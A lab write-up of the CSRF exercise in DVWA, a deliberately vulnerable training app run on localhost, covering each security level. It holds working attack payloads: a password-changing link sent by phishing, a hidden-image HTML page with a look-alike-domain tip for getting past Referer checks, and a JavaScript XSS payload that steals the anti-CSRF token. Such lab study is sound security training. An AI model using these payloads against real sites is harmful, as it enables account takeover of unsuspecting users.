# DVWA - Cross Site Request Forgery

CSRF is an attack that forces an end user to execute unwanted actions on a web application in which they are currently authenticated. With a little help of social engineering (such as sending a link via email/chat), an attacker may force the users of a web application to execute actions of the attacker's choosing. A successful CSRF exploit can compromise end user data and operation in case of normal user. If the targeted end user is the administrator account, this can compromise the entire web application. This attack may also be called "XSRF", similar to "Cross Site scripting (XSS)", and they are often used together.

Objective: make the current user change their own password, without them knowing about their actions, using a CSRF attack.

## Security Level: Low

![alt text](pics/crsf_lowSec1.png)

To make the user change their password, we first need to figure out how password changing is implemented. Filling in the password change form, we notice that the URL becomes:

```
http://localhost:4280/vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change
```

The website makes a `GET` request. Therefore, we can quite easily manufacture a malicious link by configuring the URL params:

```
http://localhost:4280/vulnerabilities/csrf/?password_new=HACKED&password_conf=HACKED&Change=Change
```

The next step would be a phishing attack / social engineering. We would present the target user with the link in an innocuous way, such as [Access the important document here](http://localhost:4280/vulnerabilities/csrf/?password_new=HACKED&password_conf=HACKED&Change=Change). If the user clicks the link, we will get access to the applicaiton:

![alt text](pics/crsf_lowSec2.png)

## Security Level: Medium

The form still sends a get request, but if we try the same trick, we get an error:

```
Warning: Undefined array key "HTTP_REFERER" in /var/www/html/vulnerabilities/csrf/source/medium.php on line 5

Deprecated: stripos(): Passing null to parameter #1 ($haystack) of type string is deprecated in /var/www/html/vulnerabilities/csrf/source/medium.php on line 5

Warning: Cannot modify header information - headers already sent by (output started at /var/www/html/vulnerabilities/csrf/source/medium.php:5) in /var/www/html/dvwa/includes/dvwaPage.inc.php on line 385

Warning: Cannot modify header information - headers already sent by (output started at /var/www/html/vulnerabilities/csrf/source/medium.php:5) in /var/www/html/dvwa/includes/dvwaPage.inc.php on line 386

Warning: Cannot modify header information - headers already sent by (output started at /var/www/html/vulnerabilities/csrf/source/medium.php:5) in /var/www/html/dvwa/includes/dvwaPage.inc.php on line 387
```

The code is trying to verify that the request originated from the same server. It does this by checking the Referer HTTP header. Since we copy-pasted the URL directly into your browser's address bar, the browser sent the request without a Referer header, resulting in a crash.

But there is a flaw: the code is only checking if the URL contains the domain name (localhost), and thus we can exploit by creating a malicious web page with the password change link embedded in it hosted on our own server with the same name. We create a simple HTML file:

```HTML
<html>
  <body>
    <h1>Check out this cool picture!</h1>
    
    <img src="http://localhost:4280/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change" style="display:none;" />
    
  </body>
</html>
```

and start a server: `python3 -m http.server 8000`

When the target user navigates to the link `http://localhost:8000/coolImage.html`, their password gets changed in the background. We verify:

![alt text](pics/crsf_medSec1.png)

> In the real world, it would be impossible for two people to own the exact same domain name. However, that does not matter. All we care about is owning a domain that contains the letters of the target domain. For example, if we were targeting `bank.com`, we could buy a domain called `bank.com.hacker-site.com`.

## Security Level: High

Now when we submit the password change form, we see that an anti CRSF token is included:

```
http://localhost:4280/vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change&user_token=225d9736deeb63a1bd23afc47e918197#
```

To bypass this, we would simply pair with another exploit. In this case that would be Cross-Site Scripting. Using an XSS exploit, we would get the following script to run on the client-side and change the password:

```javascript
// Step 1: Silently fetch the CSRF page to get a fresh token
fetch('http://localhost:4280/vulnerabilities/csrf/')
  .then(response => response.text())
  .then(html => {
    // Step 2: Parse the HTML to find the hidden 'user_token'
    let parser = new DOMParser();
    let doc = parser.parseFromString(html, 'text/html');
    let token = doc.querySelector("input[name='user_token']").value;

    console.log("Stolen Token: " + token);

    // Step 3: Send the password change request with the stolen token
    let changeUrl = 'http://localhost:4280/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change&user_token=' + token;
    
    return fetch(changeUrl);
  })
  .then(response => {
    console.log("Attack executed! Password should be 'hacked'");
    alert("Attack executed! Try logging in with 'hacked'");
  });
```

## Security Level: Impossible

At this level, the site requires the user to give their current password as well as the new password. As the attacker does not know this, the site is protected against CSRF style attacks.